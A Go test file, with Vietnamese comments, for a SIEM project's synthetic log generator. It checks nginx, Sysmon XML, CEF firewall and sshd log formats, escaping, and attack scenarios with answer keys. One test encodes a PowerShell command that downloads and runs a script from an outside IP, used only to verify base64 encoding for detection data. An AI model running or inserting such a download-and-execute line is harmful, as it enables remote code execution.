package loggen

import (
	"encoding/base64"
	"maps"
	"math/rand/v2"
	"regexp"
	"slices"
	"strings"
	"testing"
	"time"
	"unicode/utf16"

	"github.com/duongbui234/siem-go/internal/normalize/parsers"
	"github.com/duongbui234/siem-go/internal/normalize/parsers/winevent"
)

var t0 = time.Date(2026, 11, 25, 9, 0, 0, 0, ict)

// Bất biến quan trọng nhất của bộ sinh: Message KHÔNG chứa xuống dòng. Bên nhận
// tách bản ghi bằng '\n' (LF framing); một '\n' lọt vào giữa message
// sẽ cắt một bản ghi thành hai. Test này chạy nhiều bản ghi để bắt cả trường
// hợp hiếm.
func TestSources_KhongCoXuongDong(t *testing.T) {
	rng := rand.New(rand.NewPCG(1, 2))
	for _, ws := range DefaultSources() {
		for range 2000 {
			r := ws.Source.Next(t0, rng)
			if strings.ContainsAny(r.Message, "\r\n") {
				t.Fatalf("%s sinh message có xuống dòng: %q", r.Kind, r.Message)
			}
		}
	}
}

func TestSources_TruongBatBuoc(t *testing.T) {
	rng := rand.New(rand.NewPCG(1, 2))
	for _, ws := range DefaultSources() {
		src := ws.Source
		// t.Run tạo test con; tên hiện trong output: TestSources_TruongBatBuoc/sshd
		t.Run(string(src.Kind()), func(t *testing.T) {
			for range 500 {
				r := src.Next(t0, rng)
				switch {
				case r.Kind != src.Kind():
					t.Fatalf("Kind = %q, muốn %q", r.Kind, src.Kind())
				case !r.Time.Equal(t0):
					t.Fatalf("Time = %v, muốn %v", r.Time, t0)
				case r.Host == "" || r.App == "" || r.Message == "":
					t.Fatalf("thiếu trường: %+v", r) // %+v in struct kèm tên field
				case r.Scenario != "":
					t.Fatalf("traffic nền không được mang nhãn kịch bản: %q", r.Scenario)
				}
			}
		})
	}
}

// Kiểm tra từng nguồn sinh ĐÚNG định dạng của nó. Parser đọc đúng các
// định dạng này; nếu bộ sinh sai định dạng thì parser có đúng cũng vô ích.

// Biểu thức chính quy cho định dạng combined. Backtick giúp khỏi escape '\'.
var combinedRe = regexp.MustCompile(
	`^\S+ - - \[\d{2}/\w{3}/\d{4}:\d{2}:\d{2}:\d{2} [+-]\d{4}\] "(GET|POST) \S+ HTTP/1\.1" \d{3} \d+ "[^"]*" "[^"]*"$`)

func TestNginx_DinhDangCombined(t *testing.T) {
	rng := rand.New(rand.NewPCG(3, 4))
	for range 1000 {
		r := Nginx{}.Next(t0, rng)
		if !combinedRe.MatchString(r.Message) {
			t.Fatalf("không đúng định dạng combined: %s", r.Message)
		}
	}
}

// TestSysmon_XMLHopLe: nhiễu nền Sysmon đọc được bằng đúng bộ đọc XML Windows mà parser đi kèm dùng, mang một trong bốn
// loại sự kiện, và tên máy trong XML khớp Host của bản ghi.
func TestSysmon_XMLHopLe(t *testing.T) {
	rng := rand.New(rand.NewPCG(5, 6))
	seen := map[string]bool{}
	for range 2000 {
		r := Sysmon{}.Next(t0, rng)
		ev, err := winevent.Parse([]byte(r.Message))
		if err != nil {
			t.Fatalf("XML hỏng: %v\n%s", err, r.Message)
		}
		if ev.Computer != r.Host || !strings.HasPrefix(ev.Key, "Microsoft-Windows-Sysmon/Operational/") || !ev.Time.Equal(r.Time) {
			t.Fatalf("sự kiện = %q %q %v, muốn máy %q lúc %v", ev.Computer, ev.Key, ev.Time, r.Host, r.Time)
		}
		seen[ev.Key[strings.LastIndexByte(ev.Key, '/')+1:]] = true
	}
	if want := map[string]bool{"1": true, "3": true, "10": true, "22": true}; !maps.Equal(seen, want) {
		t.Errorf("mã sự kiện đã sinh = %v, muốn %v", seen, want)
	}
}

// TestWinEvent_Escapes: giá trị mang ký tự của XML (dấu nháy, "<", "&", xuống dòng) đọc lại đúng nguyên văn, và không
// làm sự kiện thành hai dòng.
func TestWinEvent_Escapes(t *testing.T) {
	const value = "\"a\" <b> & 'c'\nd"
	r := sysmonRecord(t0, "WS-001", 1, winField{"CommandLine", value})
	if strings.ContainsAny(r.Message, "\r\n") {
		t.Fatalf("XML có xuống dòng: %q", r.Message)
	}
	ev, err := winevent.Parse([]byte(r.Message))
	if err != nil {
		t.Fatal(err)
	}
	i := slices.IndexFunc(ev.Fields, func(f parsers.Field) bool { return f.Name == "CommandLine" })
	if i < 0 || ev.Fields[i].Value != value {
		t.Errorf("đọc lại %+v, muốn CommandLine = %q", ev.Fields, value)
	}
}

func TestFirewall_DinhDangCEF(t *testing.T) {
	rng := rand.New(rand.NewPCG(7, 8))
	for range 1000 {
		r := Firewall{}.Next(t0, rng)
		// 7 trường header + extension = 8 phần khi tách theo '|'.
		// (Dữ liệu sinh ra không chứa '|' cần escape nên tách thẳng được.)
		parts := strings.Split(r.Message, "|")
		if len(parts) != 8 || parts[0] != "CEF:0" {
			t.Fatalf("CEF sai cấu trúc (%d phần): %s", len(parts), r.Message)
		}
		for _, key := range []string{"rt=", " src=", " dst=", " spt=", " dpt=", " act="} {
			if !strings.Contains(parts[7], key) {
				t.Fatalf("extension thiếu %q: %s", key, parts[7])
			}
		}
	}
}

func TestCEFEscape(t *testing.T) {
	if got, want := cefHeader(`a|b\c`), `a\|b\\c`; got != want {
		t.Errorf("cefHeader = %q, muốn %q", got, want)
	}
	if got, want := cefExt("a=b\\c\nd"), `a\=b\\c\nd`; got != want {
		t.Errorf("cefExt = %q, muốn %q", got, want)
	}
}

func TestScenarios(t *testing.T) {
	for _, sc := range DefaultScenarios() {
		t.Run(sc.Name, func(t *testing.T) {
			rng := rand.New(rand.NewPCG(9, 10))
			recs := sc.Build(t0, rng)
			if len(recs) == 0 {
				t.Fatal("kịch bản không sinh bản ghi nào")
			}
			prev := t0
			for i, r := range recs {
				if r.Scenario != sc.Name {
					t.Errorf("bản ghi %d mang nhãn %q, muốn %q", i, r.Scenario, sc.Name)
				}
				if !r.Time.After(prev) && (i == 0 || !r.Time.Equal(prev)) {
					t.Errorf("bản ghi %d có Time %v không sau %v", i, r.Time, prev)
				}
				if strings.ContainsAny(r.Message, "\r\n") {
					t.Errorf("bản ghi %d có xuống dòng", i)
				}
				prev = r.Time
			}
			if _, ok := ScenarioByName(sc.Name); !ok {
				t.Errorf("ScenarioByName(%q) không tìm thấy", sc.Name)
			}
			// Đáp án không được mang giá trị rỗng: thực thể rỗng nghĩa là bản ghi thiếu trường mà đáp án cần.
			for _, d := range sc.Answer(recs) {
				if d.Rule == "" || len(d.Entity) == 0 || slices.Contains(d.Entity, "") {
					t.Errorf("dòng đáp án thiếu: %+v", d)
				}
			}
		})
	}
}

// Giải mã ngược để chắc chắn chuỗi -enc chạy được thật trên PowerShell:
// base64 → UTF-16LE → chuỗi gốc.
func TestEncodePowershell_GiaiMaNguocDuoc(t *testing.T) {
	const script = "IEX (New-Object Net.WebClient).DownloadString('http://5.188.1.2/a.ps1')"
	raw, err := base64.StdEncoding.DecodeString(encodePowershell(script))
	if err != nil {
		t.Fatal(err)
	}
	if len(raw)%2 != 0 {
		t.Fatalf("UTF-16 phải có số byte chẵn, có %d", len(raw))
	}
	u := make([]uint16, len(raw)/2)
	for i := range u {
		u[i] = uint16(raw[2*i]) | uint16(raw[2*i+1])<<8
	}
	if got := string(utf16.Decode(u)); got != script {
		t.Errorf("giải mã ra %q, muốn %q", got, script)
	}
}

// Trọng số phải được tôn trọng: nguồn 3 phần phải ra gấp khoảng 3 lần nguồn 1 phần.
func TestPick_TheoTrongSo(t *testing.T) {
	sources := []WeightedSource{{Source: SSHD{}, Weight: 1}, {Source: Nginx{}, Weight: 3}}
	rng := rand.New(rand.NewPCG(11, 12))
	count := map[Kind]int{}
	const n = 40000
	for range n {
		count[pick(sources, 4, rng).Kind()]++
	}
	// Kỳ vọng 10000 và 30000; cho phép lệch 3%.
	if c := count[KindSSHD]; c < 9700 || c > 10300 {
		t.Errorf("sshd được chọn %d lần, kỳ vọng ~10000", c)
	}
}
